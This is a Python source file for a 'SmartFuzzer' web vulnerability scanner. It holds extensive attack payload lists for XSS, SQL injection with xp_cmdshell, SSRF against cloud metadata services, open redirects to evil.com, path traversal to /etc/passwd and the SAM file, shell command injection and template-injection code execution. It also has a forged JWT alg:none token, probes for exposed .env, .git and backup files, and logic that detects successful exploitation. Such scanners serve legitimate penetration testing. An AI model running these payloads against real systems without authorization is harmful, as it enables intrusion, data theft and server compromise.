import os
import re
import json
import random
import hashlib
import time
from collections import defaultdict
from typing import Dict, List, Any, Tuple
from urllib.parse import urlparse, urlencode, parse_qs, urljoin


class SmartFuzzer:
    """Intelligent fuzzer that generates test cases based on context.
    Not random — adapts payloads to the target's technology stack."""

    XSS_PAYLOADS = [
        '<script>alert(1)</script>',
        '"><img src=x onerror=alert(1)>',
        "'-alert(1)-'",
        '<svg/onload=alert(1)>',
        'javascript:alert(1)',
        '{{7*7}}',
        '${7*7}',
        '<details open ontoggle=alert(1)>',
        '"><iframe src=javascript:alert(1)>',
        "' OR '1'='1",
    ]

    SQLI_PAYLOADS = [
        "' OR '1'='1",
        "' UNION SELECT NULL--",
        "1; WAITFOR DELAY '0:0:5'--",
        "' AND SLEEP(5)--",
        "1' ORDER BY 1--",
        "' OR 1=1#",
        "admin'--",
        "1' AND '1'='1",
        "' UNION ALL SELECT NULL,NULL,NULL--",
        "'; EXEC xp_cmdshell('whoami')--",
    ]

    SSRF_PAYLOADS = [
        'http://169.254.169.254/latest/meta-data/',
        'http://metadata.google.internal/computeMetadata/v1/',
        'http://127.0.0.1:80',
        'http://localhost:22',
        'http://[::1]:80',
        'file:///etc/passwd',
        'dict://localhost:6379/',
        'gopher://localhost:6379/_INFO',
        'http://0x7f000001',
        'http://0177.0.0.1',
    ]

    REDIRECT_PAYLOADS = [
        'https://evil.com',
        '//evil.com',
        '/\\evil.com',
        'javascript:alert(1)',
        'data:text/html,<script>alert(1)</script>',
        '//evil.com%2f..',
        'https://evil.com%00.legitimate.com',
        '/%2f%2fevil.com',
        '///evil.com',
        '////evil.com',
    ]

    PATH_TRAVERSAL_PAYLOADS = [
        '../../../etc/passwd',
        '..\\..\\..\\windows\\system32\\config\\sam',
        '....//....//....//etc/passwd',
        '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
        '..%252f..%252f..%252fetc/passwd',
        '..%c0%af..%c0%af..%c0%afetc/passwd',
        '/proc/self/environ',
        '/proc/self/cmdline',
    ]

    COMMAND_INJECTION_PAYLOADS = [
        '; whoami',
        '| whoami',
        '`whoami`',
        '$(whoami)',
        '; cat /etc/passwd',
        '| cat /etc/passwd',
        '& ping -c 5 127.0.0.1 &',
        '| ping -c 5 127.0.0.1',
        '; sleep 5',
        '| sleep 5',
    ]

    SSTI_PAYLOADS = [
        '{{7*7}}',
        '${7*7}',
        '<%= 7*7 %>',
        '{{config}}',
        '{{self.__class__.__mro__[1].__subclasses__()}}',
        '${T(java.lang.Runtime).getRuntime().exec("whoami")}',
        '#{7*7}',
        '*{7*7}',
        '{{lipsum.__globals__["os"].popen("whoami").read()}}',
    ]

    def __init__(self, timeout: int = 10):
        self.timeout = timeout
        self.results = []
        self.wordlist_payloads = defaultdict(list)

    def generate_url_payloads(self, url: str) -> List[Dict]:
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        payloads = []

        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ''

            # Detect parameter type and select payloads
            param_type = self._detect_param_type(param_name, original_value)
            test_payloads = self._get_payloads_for_type(param_type)

            for payload_name, payload_value in test_payloads:
                test_url = self._inject_payload(url, param_name, payload_value)
                payloads.append({
                    'url': test_url,
                    'param': param_name,
                    'payload_name': payload_name,
                    'payload_value': payload_value,
                    'original_value': original_value,
                    'type': param_type,
                    'severity': self._get_severity(payload_name),
                })

        return payloads

    def generate_header_payloads(self, url: str) -> List[Dict]:
        payloads = []

        # Host header injection
        host_payloads = [
            ('Host: evil.com', {'Host': 'evil.com'}),
            ('X-Forwarded-Host: evil.com', {'X-Forwarded-Host': 'evil.com'}),
            ('X-Original-URL: /admin', {'X-Original-URL': '/admin'}),
            ('X-Rewrite-URL: /admin', {'X-Rewrite-URL': '/admin'}),
            ('X-Forwarded-For: 127.0.0.1', {'X-Forwarded-For': '127.0.0.1'}),
            ('X-Forwarded-For: ::1', {'X-Forwarded-For': '::1'}),
            ('X-Custom-IP-Authorization: 127.0.0.1', {'X-Custom-IP-Authorization': '127.0.0.1'}),
            ('Referer: admin', {'Referer': 'admin'}),
        ]

        for name, headers in host_payloads:
            payloads.append({
                'url': url,
                'headers': headers,
                'payload_name': name,
                'type': 'header_injection',
                'severity': 'HIGH',
            })

        return payloads

    def generate_path_payloads(self, base_url: str) -> List[Dict]:
        payloads = []
        parsed = urlparse(base_url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        paths = [
            # Admin panels
            ('/admin', 'admin_panel'),
            ('/administrator', 'admin_panel'),
            ('/wp-admin', 'admin_panel'),
            ('/phpmyadmin', 'admin_panel'),
            ('/cpanel', 'admin_panel'),
            ('/manager', 'admin_panel'),
            ('/dashboard', 'admin_panel'),
            ('/console', 'admin_panel'),

            # API docs
            ('/api-docs', 'api_docs'),
            ('/swagger.json', 'api_docs'),
            ('/openapi.json', 'api_docs'),
            ('/graphql', 'api_docs'),
            ('/graphiql', 'api_docs'),

            # Debug
            ('/.env', 'config_exposure'),
            ('/.git/config', 'config_exposure'),
            ('/.git/HEAD', 'config_exposure'),
            ('/wp-config.php.bak', 'config_exposure'),
            ('/web.config.bak', 'config_exposure'),
            ('/.htaccess', 'config_exposure'),
            ('/.htpasswd', 'config_exposure'),
            ('/server-status', 'config_exposure'),
            ('/server-info', 'config_exposure'),
            ('/debug', 'debug'),
            ('/trace', 'debug'),
            ('/actuator', 'debug'),
            ('/actuator/health', 'debug'),
            ('/actuator/env', 'debug'),

            # Backup files
            ('/backup.zip', 'backup'),
            ('/backup.sql', 'backup'),
            ('/dump.sql', 'backup'),
            ('/db.sql', 'backup'),
            ('/site.zip', 'backup'),
            ('/www.zip', 'backup'),

            # Common files
            ('/robots.txt', 'info'),
            ('/sitemap.xml', 'info'),
            ('/crossdomain.xml', 'info'),
            ('/favicon.ico', 'info'),
            ('/.well-known/security.txt', 'info'),
        ]

        for path, path_type in paths:
            payloads.append({
                'url': urljoin(base, path),
                'path': path,
                'payload_name': f'Path probe: {path}',
                'type': path_type,
                'severity': 'HIGH' if path_type in ['config_exposure', 'backup', 'debug'] else 'MEDIUM',
            })

        return payloads

    def _detect_param_type(self, name: str, value: str) -> str:
        name_lower = name.lower()
        if any(k in name_lower for k in ['id', 'uid', 'user_id', 'account', 'order']):
            return 'id'
        if any(k in name_lower for k in ['url', 'redirect', 'next', 'return', 'goto', 'link']):
            return 'url'
        if any(k in name_lower for k in ['search', 'query', 'q', 'keyword', 'term']):
            return 'search'
        if any(k in name_lower for k in ['file', 'path', 'page', 'template', 'include']):
            return 'path'
        if any(k in name_lower for k in ['cmd', 'exec', 'command', 'ping', 'host']):
            return 'command'
        if any(k in name_lower for k in ['callback', 'webhook', 'notify', 'return_url']):
            return 'callback'
        if any(k in name_lower for k in ['name', 'title', 'desc', 'message', 'comment', 'text']):
            return 'text'
        return 'generic'

    def _get_payloads_for_type(self, param_type: str) -> List[Tuple[str, str]]:
        if param_type == 'id':
            return [
                ('SQLi: OR 1=1', "' OR '1'='1"),
                ('IDOR: sequential', '1'),
                ('IDOR: sequential+1', '99999'),
                ('NoSQLi: operator', '{"$gt":""}'),
                ('Integer overflow', '999999999999'),
            ]
        elif param_type == 'url':
            return [
                ('Open redirect', 'https://evil.com'),
                ('SSRF internal', 'http://169.254.169.254'),
                ('SSRF localhost', 'http://127.0.0.1'),
                ('XSS javascript', 'javascript:alert(1)'),
                ('Protocol file', 'file:///etc/passwd'),
            ]
        elif param_type == 'search':
            return [
                ('XSS basic', '<script>alert(1)</script>'),
                ('XSS img', '"><img src=x onerror=alert(1)>'),
                ('SQLi UNION', "' UNION SELECT NULL--"),
                ('SSTI Jinja', '{{7*7}}'),
                ('XSS event', "'-alert(1)-'"),
            ]
        elif param_type == 'path':
            return [
                ('Traversal unix', '../../../etc/passwd'),
                ('Traversal windows', '..\\..\\..\\windows\\system32\\config\\sam'),
                ('Traversal encoded', '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd'),
                ('Null byte', 'test%00.html'),
                ('SSTI', '{{7*7}}'),
            ]
        elif param_type == 'command':
            return [
                ('Command inject ;', '; whoami'),
                ('Command inject |', '| whoami'),
                ('Command inject backtick', '`whoami`'),
                ('Command inject $', '$(whoami)'),
                ('Time-based', '; sleep 5'),
            ]
        elif param_type == 'callback':
            return [
                ('SSRF internal', 'http://169.254.169.254'),
                ('SSRF localhost', 'http://localhost:80'),
                ('XSS webhook', 'javascript:alert(1)'),
                ('Open redirect', 'https://evil.com'),
            ]
        elif param_type == 'text':
            return [
                ('XSS basic', '<script>alert(1)</script>'),
                ('XSS svg', '<svg/onload=alert(1)>'),
                ('HTML injection', '<h1>injected</h1>'),
                ('SSTI', '{{7*7}}'),
                ('SQLi basic', "' OR '1'='1"),
            ]
        else:
            return [
                ('XSS basic', '<script>alert(1)</script>'),
                ('SQLi basic', "' OR '1'='1"),
                ('SSTI basic', '{{7*7}}'),
                ('Path traversal', '../../../etc/passwd'),
                ('Null byte', 'test%00'),
            ]

    def _inject_payload(self, url: str, param: str, payload: str) -> str:
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        params[param] = [payload]
        new_query = urlencode(params, doseq=True)
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

    def _get_severity(self, payload_name: str) -> str:
        if any(k in payload_name.lower() for k in ['rce', 'command', 'ssrf internal', 'deserialization']):
            return 'CRITICAL'
        if any(k in payload_name.lower() for k in ['sqli', 'xss', 'ssrf', 'traversal', 'redirect']):
            return 'HIGH'
        if any(k in payload_name.lower() for k in ['ssti', 'injection', 'html']):
            return 'HIGH'
        return 'MEDIUM'

    def analyze_response_for_vuln(self, original_response: str, test_response: str,
                                    payload: str, payload_type: str) -> Dict:
        """Analyze fuzz response to determine if vulnerability exists."""

        result = {'vulnerable': False, 'confidence': 0, 'evidence': ''}

        # Check if payload is reflected
        if payload in test_response and payload not in original_response:
            result['vulnerable'] = True
            result['confidence'] = 0.8
            result['evidence'] = f'Payload reflected in response: {payload[:50]}'

        # Check for SQL error messages
        sql_errors = ['sql syntax', 'mysql_', 'postgresql', 'sqlite', 'ORA-', 'SQL Server',
                      'Unclosed quotation mark', 'unterminated']
        for err in sql_errors:
            if err.lower() in test_response.lower() and err.lower() not in original_response.lower():
                result['vulnerable'] = True
                result['confidence'] = 0.9
                result['evidence'] = f'SQL error exposed: {err}'
                break

        # Check for command execution output
        cmd_indicators = ['root:', 'uid=', 'gid=', 'www-data', 'nt authority']
        for indicator in cmd_indicators:
            if indicator in test_response.lower() and indicator not in original_response.lower():
                result['vulnerable'] = True
                result['confidence'] = 0.95
                result['evidence'] = f'Command output detected: {indicator}'
                break

        # Check for path traversal
        if 'root:' in test_response and 'root:' not in original_response:
            result['vulnerable'] = True
            result['confidence'] = 0.95
            result['evidence'] = '/etc/passwd content detected'

        # Check for SSRF indicators
        if 'ami-' in test_response or 'instance-id' in test_response:
            result['vulnerable'] = True
            result['confidence'] = 0.95
            result['evidence'] = 'Cloud metadata response detected'

        # Check for SSTI
        if '49' in test_response and '{{7*7}}' in payload:
            result['vulnerable'] = True
            result['confidence'] = 0.9
            result['evidence'] = 'Template expression evaluated: 7*7=49'

        # Check for different response (potential auth bypass)
        if len(test_response) != len(original_response):
            if abs(len(test_response) - len(original_response)) > 100:
                result['confidence'] = max(result['confidence'], 0.5)
                if not result['vulnerable']:
                    result['evidence'] = f'Response size changed: {len(original_response)} → {len(test_response)}'

        return result

    def generate_smart_payloads(self, url: str, headers: Dict, body: str) -> List[Dict]:
        """Generate context-aware payloads based on what we see in the page."""

        payloads = []
        parsed = urlparse(url)

        # URL-based payloads
        if parsed.query:
            payloads.extend(self.generate_url_payloads(url))

        # Header-based payloads
        payloads.extend(self.generate_header_payloads(url))

        # Path-based payloads
        payloads.extend(self.generate_path_payloads(url))

        # Context-aware payloads based on body content
        if 'react' in body.lower() or '__NEXT_DATA__' in body:
            payloads.append({
                'url': url, 'payload_name': 'React prototype pollution',
                'payload_value': '{"__proto__":{"isAdmin":true}}',
                'type': 'prototype_pollution', 'severity': 'HIGH',
            })

        if 'graphql' in body.lower():
            payloads.append({
                'url': url, 'payload_name': 'GraphQL introspection',
                'payload_value': '{"query":"{__schema{types{name fields{name}}}}"}',
                'type': 'graphql_introspection', 'severity': 'MEDIUM',
            })

        if 'jwt' in body.lower() or 'eyJ' in body:
            payloads.append({
                'url': url, 'payload_name': 'JWT alg:none bypass',
                'payload_value': 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.',
                'type': 'jwt_bypass', 'severity': 'CRITICAL',
            })

        return payloads

    def load_wordlists(self, wordlist_path="datasets/wordlist_payloads.json"):
        """Load payloads from integrated wordlists."""
        if not os.path.exists(wordlist_path):
            return
        
        with open(wordlist_path, 'r', encoding='utf-8') as f:
            data = json.load(f)
        
        payloads = data.get('payloads', {})
        for category, items in payloads.items():
            for item in items[:50]:  # Top 50 per category
                payload = item.get('payload', '')
                if payload and len(payload) > 3:
                    self.wordlist_payloads[category].append({
                        'payload': payload,
                        'source': item.get('source', 'wordlist'),
                    })
        
        total = sum(len(v) for v in self.wordlist_payloads.values())
        print(f"  Loaded {total} wordlist payloads from {len(payloads)} categories")

    def get_wordlist_payloads(self, category: str, limit: int = 20) -> list:
        """Get payloads from wordlists for a specific category."""
        return self.wordlist_payloads.get(category, [])[:limit]
